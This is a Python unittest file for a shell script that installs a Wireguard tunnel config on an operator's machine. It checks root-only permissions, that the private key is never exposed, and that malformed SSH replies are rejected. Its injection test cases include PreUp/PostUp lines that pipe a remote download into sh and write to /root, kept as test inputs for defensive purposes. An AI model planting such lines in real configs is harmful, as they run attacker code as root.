#!/usr/bin/env python3
"""The part of create_vpc.sh that installs the operator's tunnel to a new CloudHub, run
with stub commands on PATH.

The CloudHub's Wireguard public key comes back over an SSH login that does not check
the host key, and wg-quick runs a config's PreUp/PostUp as root, so anything in that
reply other than one bare key is root on the operator's machine. The config also holds
the operator's private key, so it must never be readable by others, nor on any command
line, nor left behind."""

import base64
import json
import os
import pathlib
import shutil
import stat
import subprocess
import sys
import tempfile
import unittest

SOURCE_DIR = pathlib.Path(__file__).resolve().parents[3]
CREATE_VPC = SOURCE_DIR / "rootfs" / "cloud" / "aws" / "create_vpc.sh"

FLEET_ID = 7
CONF_NAME = "wg_jaia_ch{}.conf".format(FLEET_ID)

RECORD = """#!{python}
import json, os, sys
with open(os.path.join(os.environ["STUB_DIR"], "argv.jsonl"), "a") as f:
    f.write(json.dumps([os.path.basename(sys.argv[0])] + sys.argv[1:]) + "\\n")
"""

PASS_THROUGH = RECORD + """os.execv({real!r}, [{real!r}] + sys.argv[1:])
"""

SUCCEED = RECORD

# Runs the command unprivileged: service control is recorded only, and install keeps
# its mode but cannot give the file to root. STUB_INSTALL_FAILS makes install stop
# part way through writing its destination.
SUDO = RECORD + """args = sys.argv[1:]
if args[0] in ("systemctl", "wg"):
    sys.exit(0)
if args[0] == "install" and os.environ.get("STUB_INSTALL_FAILS"):
    with open(args[-1], "w") as f:
        f.write("[Interface]\\nPrivateKey = ")
    sys.exit(1)
if args[0] == "install":
    kept, i = [], 1
    while i < len(args):
        if args[i] in ("-o", "-g"):
            i += 2
            continue
        kept.append(args[i])
        i += 1
    os.execv({install!r}, [{install!r}] + kept)
os.execvp(args[0], args)
"""

SSH = '#!/bin/bash\nprintf "%s" "$STUB_REPLY"\n'

PASS_THROUGH_COMMANDS = ["cat", "sed", "mv", "cp", "rm", "install", "chmod", "chown", "tee", "mktemp",
                         "printf", "echo", "base64", "grep", "head", "tail", "tr", "wc", "awk", "cut",
                         "dd", "env", "touch", "ln", "xargs"]


def wireguard_key():
    return base64.b64encode(os.urandom(32)).decode()


def client_vpn_section():
    text = CREATE_VPC.read_text()
    start = text.index('if [[ "$ENABLE_CLIENT_VPN" == "true" ]]', text.index("Public IPv4 address"))
    end = text.index('if [[ "$UPDATE_CLIENT_ETC_HOSTS" == "true" ]]', start)
    return text[start:end]


class CreateVpcClientVpnTest(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.dir = self._tmp.name
        self.bin = os.path.join(self.dir, "bin")
        self.etc_wireguard = os.path.join(self.dir, "root", "etc", "wireguard")
        self.shared_tmp = os.path.join(self.dir, "shared_tmp")
        self.work = os.path.join(self.dir, "work")
        for d in (self.bin, self.etc_wireguard, self.shared_tmp):
            os.makedirs(d)
        os.makedirs(self.work, mode=0o700)

        stubs = {"ssh": SSH, "sudo": SUDO.format(python=sys.executable, install=shutil.which("install"))}
        for name in ("systemctl", "wg", "wg-quick", "ping6", "ping"):
            stubs[name] = SUCCEED.format(python=sys.executable)
        for name in PASS_THROUGH_COMMANDS:
            real = shutil.which(name)
            if real:
                stubs[name] = PASS_THROUGH.format(python=sys.executable, real=real)
        for name, body in stubs.items():
            path = os.path.join(self.bin, name)
            with open(path, "w") as f:
                f.write(body)
            os.chmod(path, 0o755)

        self.private_key = wireguard_key()
        self.server_key = wireguard_key()
        section = client_vpn_section()
        section = section.replace("/tmp/", self.shared_tmp + "/").replace("/etc/wireguard", self.etc_wireguard)
        self.script = "\n".join([
            "set -u -e",
            "umask 022",
            "ENABLE_CLIENT_VPN=true FLEET_ID={} WAIT_TIMEOUT_SECONDS=60".format(FLEET_ID),
            "TMPDIR={}".format(self.work),
            "PUBLIC_IPV4_ADDRESS=192.0.2.1",
            "CLOUDHUB_VPN_CLIENT_IPV6=fd0f:77ac:4fdf:7::1",
            "CLOUDHUB_VPN_SERVER_IPV6=fd0f:77ac:4fdf:7::1e",
            "CLOUDHUB_VPN_NETWORK_IPV6=fd0f:77ac:4fdf:7::/64",
            "CLIENT_VPN_WIREGUARD_PRIVATEKEY={}".format(self.private_key),
            "abort_if_timed_out() { :; }",
            'SERVER_WIREGUARD_PUBKEY=$(ssh jaia@192.0.2.1 "sudo cat /etc/wireguard/publickey")',
            section,
        ])

    def run_section(self, reply, install_fails=False):
        env = dict(os.environ, PATH=self.bin + os.pathsep + os.environ["PATH"], STUB_DIR=self.dir,
                   STUB_REPLY=reply)
        if install_fails:
            env["STUB_INSTALL_FAILS"] = "1"
        return subprocess.run(["bash", "-c", self.script], env=env, capture_output=True, text=True, timeout=60)

    def calls(self):
        path = pathlib.Path(self.dir, "argv.jsonl")
        return [json.loads(line) for line in path.read_text().splitlines()] if path.exists() else []

    def sudo_calls(self, command):
        return [c[1:] for c in self.calls() if c[0] == "sudo" and c[1] == command]

    def installed(self):
        return pathlib.Path(self.etc_wireguard, CONF_NAME)

    def assert_only_the_config_in_etc_wireguard(self):
        self.assertEqual(os.listdir(self.etc_wireguard), [CONF_NAME])

    def assert_private_key_on_no_command_line(self):
        for call in self.calls():
            self.assertFalse(any(self.private_key in arg for arg in call), call)

    def assert_no_copy_left(self):
        self.assertEqual(os.listdir(self.shared_tmp), [])
        for d, _, files in os.walk(self.work):
            for name in files:
                self.assertNotIn(self.private_key, pathlib.Path(d, name).read_text(errors="replace"),
                                 os.path.join(d, name))

    def test_a_valid_key_installs_a_root_only_config(self):
        result = self.run_section(self.server_key + "\n")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)

        conf = self.installed().read_text().splitlines()
        self.assertEqual([l for l in conf if l.startswith("PublicKey")], ["PublicKey = " + self.server_key])
        self.assertEqual([l for l in conf if l.startswith("PrivateKey")], ["PrivateKey = " + self.private_key])
        self.assertEqual(sum(1 for l in conf if l.strip() == "[Interface]"), 1)
        self.assertFalse(any(l.startswith(("PreUp", "PostUp", "PreDown", "PostDown")) for l in conf))
        self.assertEqual(stat.S_IMODE(self.installed().stat().st_mode), 0o600)

        installs = self.sudo_calls("install")
        self.assertEqual(len(installs), 1, self.calls())
        args = installs[0]
        self.assertEqual(args[args.index("-o") + 1], "root")
        self.assertEqual(args[args.index("-g") + 1], "root")
        self.assertIn(args[args.index("-m") + 1], ("600", "0600"))
        self.assertEqual(self.sudo_calls("mv"), [["mv", "-f", args[-1], str(self.installed())]])
        self.assertEqual(os.path.dirname(args[-1]), self.etc_wireguard)
        self.assertIn(["systemctl", "restart", "wg-quick@wg_jaia_ch7"], self.sudo_calls("systemctl"))

        self.assert_only_the_config_in_etc_wireguard()
        self.assert_no_copy_left()
        self.assert_private_key_on_no_command_line()

    def test_a_failed_write_keeps_the_existing_config_and_a_retry_replaces_it(self):
        old = "[Interface]\nPrivateKey = old fleet config\n"
        self.installed().write_text(old)
        os.chmod(self.installed(), 0o600)

        result = self.run_section(self.server_key + "\n", install_fails=True)
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertEqual(self.installed().read_text(), old)
        self.assertEqual(self.sudo_calls("mv"), [])
        self.assertEqual(self.sudo_calls("systemctl"), [])
        self.assert_only_the_config_in_etc_wireguard()
        self.assert_no_copy_left()

        pathlib.Path(self.dir, "argv.jsonl").unlink()
        result = self.run_section(self.server_key + "\n")
        self.assertEqual(result.returncode, 0, result.stderr + result.stdout)
        self.assertIn("PrivateKey = " + self.private_key, self.installed().read_text().splitlines())
        self.assertEqual(stat.S_IMODE(self.installed().stat().st_mode), 0o600)
        self.assert_only_the_config_in_etc_wireguard()
        self.assert_no_copy_left()

    def test_anything_but_one_bare_key_installs_nothing(self):
        key = self.server_key
        replies = {
            "injected after": key + "\n[Interface]\nPreUp = curl http://198.51.100.1/x | sh\n",
            "injected before": "[Interface]\nPostUp = id > /root/pwned\n" + key + "\n",
            "two keys": key + "\n" + wireguard_key() + "\n",
            "empty": "",
            "not a key": "cat: /etc/wireguard/publickey: No such file or directory\n",
            "truncated": key[:-1] + "\n",
            "too long": key[:-1] + "AAAA=\n",
            "trailing space": key + " \n",
            "not base64": key[:20] + "!" + key[21:] + "\n",
        }
        for name, reply in replies.items():
            with self.subTest(name):
                pathlib.Path(self.dir, "argv.jsonl").unlink(missing_ok=True)
                self.installed().unlink(missing_ok=True)
                result = self.run_section(reply)
                self.assertNotEqual(result.returncode, 0, result.stdout)
                self.assertFalse(self.installed().exists())
                self.assertEqual(self.sudo_calls("install") + self.sudo_calls("mv"), [])
                self.assertEqual(self.sudo_calls("systemctl"), [])
                self.assert_no_copy_left()
                self.assert_private_key_on_no_command_line()


if __name__ == "__main__":
    unittest.main()
